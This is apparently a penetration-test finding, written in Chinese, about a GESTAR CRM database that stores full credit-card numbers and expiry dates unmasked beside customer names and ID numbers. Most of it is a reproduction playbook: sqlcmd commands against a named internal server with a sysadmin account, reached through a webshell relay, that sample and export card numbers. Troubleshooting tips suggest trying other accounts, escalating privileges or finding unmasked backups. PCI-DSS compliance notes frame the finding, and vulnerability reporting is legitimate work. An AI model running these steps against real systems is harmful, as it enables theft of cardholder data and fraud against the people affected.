# GESTAR CRM 明文存储持卡人 PAN（SYS_FIELDS_297）+ sysadmin 库账号全量读取

> 归类：敏感数据暴露（sensitive-data-exposure / unredacted cardholder data at rest）
> 影响：不符合 PCI-DSS 3.x —— PAN 不得明文存储、有效期不得在授权后留存。

## 一、背景与适用面

GESTAR 系 CRM 把「业务表单字段」做成通用表结构：每张表单一个 `SYS_FIELDS_<N>` 表，
列名按字段类型命名（`TYPE_*` / `CUST*`）。同一个实例（`BMV-SERVIDOR39\GESTAR_DESA`）
上并存多个库（生产 `Gestar_Masventas` 与 `Gestar_Masventas_QA` 等），表名一致。

本例 `Gestar_Masventas_QA.dbo.SYS_FIELDS_297` = 信用卡相关投诉/案例表单，字段语义：

| 列 | 含义 |
|---|---|
| `CUSTNRODOC` | 持卡人/客户 DNI（证件号） |
| `CUSTOMER` | 客户姓名 |
| `CUSTMAIL` / `CUSTTELEPHONE` | 邮箱 / 手机 |
| `TYPE_MARCA_TARJETA` | 卡品牌（Visa / Mastercard …） |
| `TYPE_TIPOTARJETA` | 卡类型（CREDITO / DEBITO） |
| `TYPE_NROCUENTA` | **完整卡号 PAN，明文，未脱敏** |
| `FECHA_VENCIMIENTO` | **卡片有效期，明文** |

实例量级：8876 行 / 6721 个唯一 DNI（即影响覆盖全量投诉客户，不是零星脏数据）。

## 二、前置条件

1. 可达 MSSQL 端口：`192.168.199.104:52403`（命名实例 `BMV-SERVIDOR39\GESTAR_DESA`，
   命名实例必须写 `host,port`，不要只写 host）。
2. 一个在该实例上为 `sysadmin` 的库账号（本例 `apdoors`，口令 `<REDACTED>`；
   权限判据见步骤 1）。
3. 一个 SQL 客户端：`sqlcmd`（10.x 可用）/ `pymssql` / `pyodbc` 均可。
   在本例中 sqlcmd 是通过业务侧 IIS 中继会话（webshell 型 aspx 中继）执行，
   即「从应用主机横向到数据库主机」；任何能在内网发起 TCP 的位置都等价。

## 三、复现步骤

### 步骤 0：连通性 + 实例确认
```bash
sqlcmd -S 192.168.199.104,52403 -U apdoors -l 8 -Q "SELECT @@SERVERNAME, @@VERSION"
# 判据：返回 BMV-SERVIDOR39\GESTAR_DESA 与 Microsoft SQL Server 2008 R2 ...
# 失败：18456 = 账号/口令/默认库问题；超时 = 端口或命名实例未起（先试 SQL Browser 1434）
```

### 步骤 1：证明账号为 sysadmin（决定「能不能全库读」）
```bash
sqlcmd -S 192.168.199.104,52403 -U apdoors -l 8 -Q "SELECT IS_SRVROLEMEMBER('sysadmin')"
# 判据：返回 1
# 返回 0/NULL ⇒ 只是普通库用户，只能读被授权库，本条影响面降级但仍可能成立
```

### 步骤 2：抽样看是否明文（**核心判据**）
```bash
sqlcmd -S 192.168.199.104,52403 -U apdoors -h-1 -W -s"|" -Q "\
SELECT TOP 5 CUSTNRODOC,CUSTOMER,TYPE_MARCA_TARJETA,TYPE_TIPOTARJETA,\
TYPE_NROCUENTA,CONVERT(varchar(10),FECHA_VENCIMIENTO,120) \
FROM Gestar_Masventas_QA.dbo.SYS_FIELDS_297 \
WHERE LEN(RTRIM(ISNULL(TYPE_NROCUENTA,''))) BETWEEN 13 AND 19 \
  AND TYPE_NROCUENTA NOT LIKE '%[^0-9]%' \
ORDER BY DOC_ID DESC"
```
判据（任一成立即证明明文存储）：
- `TYPE_NROCUENTA` 为 13–19 位纯数字（Visa/Master 真实 PAN 长度），
  且**没有 `****`、没有掩码、没有截断**；
- `FECHA_VENCIMIENTO` 给出具体到期日（如 `2026-01-01`）；
- 同一行同时带出 `CUSTNRODOC`（DNI）与 `CUSTOMER`（姓名） ⇒ PAN 与自然人可关联。

`-h-1` 去表头、`-W` 去尾随空格、`-s"|"` 用竖线分隔，避免多列在终端被挤成一团。
`CONVERT(varchar(10),…,120)` 把 datetime 转成 `YYYY-MM-DD`，否则会带 `00:00:00.000`。

### 步骤 3：量化影响面 + 落盘（受控）
```bash
# 全表规模
sqlcmd -S 192.168.199.104,52403 -U apdoors -Q "\
SELECT COUNT(*) AS rows_total, COUNT(DISTINCT CUSTNRODOC) AS dni_distinct \
FROM Gestar_Masventas_QA.dbo.SYS_FIELDS_297"
```
```bash
# 受控导出（示例取 TOP 200 到数据库主机本地临时目录，勿直接传到公网）
sqlcmd -S 192.168.199.104,52403 -U apdoors -h-1 -W -s"," -Q "\
SET NOCOUNT ON; SELECT TOP 200 CUSTNRODOC,TYPE_MARCA_TARJETA,TYPE_TIPOTARJETA,\
TYPE_NROCUENTA,CONVERT(varchar(10),FECHA_VENCIMIENTO,120) \
FROM Gestar_Masventas_QA.dbo.SYS_FIELDS_297" -o /tmp/pan297.csv
```

## 四、失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `Login failed for user 'apdoors'`（18456） | 口令轮换 / 该账号不在此实例 / 默认库被删；先用 `-d master` 显式指定库再试 |
| `Named Pipes Provider: Could not open a connection` / 超时 | 端口 52403 不通，或只开了 SQL Browser（1434）动态端口，需先查 Browser 拿实际端口 |
| `IS_SRVROLEMEMBER('sysadmin')` = 0 | 账号非高权限；换 `apdoors` 同族的其他账号，或先提权（另见 sysadmin 提权条目） |
| 步骤 2 返回 0 行 | `WHERE` 过滤太严：真实数据可能带空格、横线、或已被掩码。先跑 `SELECT TOP 5 * FROM …` 看原始形态，再放宽过滤 |
| `Invalid object name 'Gestar_Masventas_QA.dbo.SYS_FIELDS_297'` | 库名/表单编号不同（GESTAR 每张表单表号不同）；用 `SELECT name FROM sys.tables WHERE name LIKE 'SYS_FIELDS%'` 枚举后按业务含义找表 |
| `TYPE_NROCUENTA` 全是 `****` | 该实例已做脱敏 ⇒ 本条结论不成立，改找导出/备份文件或前端接口侧的未脱敏副本 |

## 五、判定与报告要点

- **成立条件**（三条同时满足才记 verified）：
  1. `IS_SRVROLEMEMBER('sysadmin')=1`；
  2. 抽样行 `TYPE_NROCUENTA` 为完整 PAN 且 `FECHA_VENCIMIENTO` 为真实有效期；
  3. 全表行数量级级（本例 8876 行 / 6721 DNI）⇒ 全量客户面。
- 报告里 PAN 只保留前 6 + 后 4（BIN + 尾号），姓名/DNI 打码；
  但**行数与唯一 DNI 数要保留**，这是"影响面"的核心量化指标。
- 合规面表述：明文 PAN + 存有效期 + 与身份信息同表 ⇒ 违反 PCI-DSS 3.2.1 / 3.3.1，
  且 QA 与生产库同实例（`apdoors` 一处凭据覆盖两库）放大了暴露半径。